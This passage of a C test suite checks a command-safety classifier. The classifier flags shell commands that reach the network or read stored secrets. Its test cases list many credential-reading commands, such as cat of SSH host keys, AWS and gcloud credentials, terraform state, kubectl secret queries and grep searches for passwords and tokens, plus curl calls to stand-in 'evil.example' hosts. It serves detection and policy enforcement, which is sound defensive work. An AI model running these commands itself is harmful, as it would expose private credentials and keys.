    m = cmd_classify_mask_session_ex("kubectl get pods --server https://k.evil.example", CMD_PLATFORM_LINUX, 0, r, sizeof r);
    ASSERT_STR_EQ(r, "reaches the network: k.evil.example");
    m = cmd_classify_mask_session_ex("curl http://evil.example", CMD_PLATFORM_LINUX, 0, r, sizeof r);
    CmdPolicy all;
    all.allowed = (int)CMD_CRITICAL;
    all.unattended = (int)CMD_CRITICAL;
    ASSERT_EQ(cmd_policy_runs_unattended(all, m), 0);
    all.unattended = (int)CMD_UNKNOWN;
    ASSERT_EQ(cmd_policy_runs_unattended(all, m), 0);
    TEST_END();
}

/* ===== M4: secret files, globs, flag values ===== */

int test_rw_secret_files_globs_and_additions(void) {
    TEST_BEGIN();
    static const char *const yes[] = {
        "cat /etc/ssh/ssh_host_*", "cat /etc/ssh/ssh_host_*_key", "cat /etc/ssh/ssh_host_ed25519_ke?",
        "cat /etc/ssh/ssh_host_rsa_ke[y]", "cat /etc/ssh/*", "cat /etc/ssh/*_key",
        "cat ~/.ssh/*", "cat ~/.aws/*", "cat .htpasswd", "cat /var/www/.htpasswd",
        "cat terraform.tfstate", "cat terraform.tfstate.backup", "cat infra/terraform.tfstate",
        "cat /etc/krb5.keytab", "cat x.keytab",
        "cat ~/.config/gcloud/application_default_credentials.json",
        "cat ~/.s3cfg", "cat client_secret.json", "cat client_secret_123.apps.googleusercontent.com.json",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(yes, 1));
    static const char *const no[] = {
        "cat /etc/ssh/sshd_config", "ls /etc/ssh", "cat /etc/ssh/ssh_host_ed25519_key.pub",
        "cat /etc/ssh/ssh_config", "cat terraform.tfvars.example", "cat x.keytab.txt",
        "ls ~/.config/gcloud", "cat s3cfg",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(no, 0));
    TEST_END();
}

int test_rw_secret_kubectl_raw_query_string(void) {
    TEST_BEGIN();
    static const char *const yes[] = {
        "kubectl get --raw '/api/v1/secrets?limit=1'", "kubectl get --raw /api/v1/secrets?limit=1",
        "kubectl get --raw /api/v1/namespaces/kube-system/secrets?limit=500",
        "kubectl get --raw=/api/v1/secrets?limit=1", "kubectl get --raw \"/api/v1/namespaces/x/secrets/\"",
        "kubectl get --raw /api/v1/secrets", "kubectl get --raw=/api/v1/namespaces/x/secrets/y",
        "kubectl get --raw '/api/v1/secrets#x'", "kubectl get secret x -o yaml",
        "kubectl get pods,secrets", "kubectl get secret/x -o json",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(yes, 1));
    static const char *const no[] = {
        "kubectl get --raw /healthz", "kubectl get --raw '/api/v1/pods?limit=1'",
        "kubectl get --raw /api/v1/namespaces/x/configmaps", "kubectl get pods", "kubectl get cm -o yaml",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(no, 0));
    TEST_END();
}

int test_rw_secret_grep_flag_values_and_patterns(void) {
    TEST_BEGIN();
    static const char *const yes[] = {
        "grep -C 3 token f", "grep -m 5 secret f", "grep -m5 secret f", 
        "grep -A2 -i pass f", "grep -e x -e password f", "grep -e password -e x f",
        "grep --regexp=x --regexp=token f", "grep -r \"\" ~/.aws", "grep -r . /etc/ssh",
        "grep -rh \"\" ~/.kube", "grep -r \"\" ~/.gnupg", "grep -r \"\" ~/.docker",
        "grep -r \"\" ~/.config/gcloud", "grep --color=never -r secret .",
        "rg -t py secret", "rg -g '*.env' secret", "rg -A 2 -m 3 password", "rg -e token",
        "rg --regexp=token", "rg -- token", "rg -i pass", "rg -r x password",
        "grep -r -i -- password .", "grep -C3 token f", "grep -i keypass f",
        "grep -ri passwd .", "grep -ri passphrase .", "grep -r PASSW .", "grep -r secret .",
        "grep -r pass .", "grep -r 'pass:' .", "grep -r 'api_key' .", "grep token f",
        "grep -r tokens .", "grep -r 'token=' .", "ag secret", "ack secret",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(yes, 1));
    static const char *const no[] = {
        "grep -c passed results.txt", "grep \"tests passed\" log.txt", "grep -r tokenize src",
        "grep -r tokenizer src", "grep -r passthrough src",
        "grep -C 3 TODO f", "grep -m 5 error f", "rg -t py TODO", "rg -A 2 -m 3 error",
        "grep -A 2 error /var/log/syslog", "grep -r TODO src", "grep error /var/log/syslog",
        "ls | grep tokenization",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(no, 0));
    TEST_END();
}

int test_rw_secret_comment_phrases(void) {
    TEST_BEGIN();
    char r[CMD_REASON_MAX];
    (void)cmd_classify_mask_session_ex("cat /etc/ssh/ssh_host_*", CMD_PLATFORM_LINUX, 0, r, sizeof r);
    ASSERT_STR_EQ(r, "reads credentials");
    (void)cmd_classify_mask_session_ex("kubectl get --raw '/api/v1/secrets?limit=1'", CMD_PLATFORM_LINUX, 0, r, sizeof r);
    ASSERT_STR_EQ(r, "reads stored secrets");
    TEST_END();
}
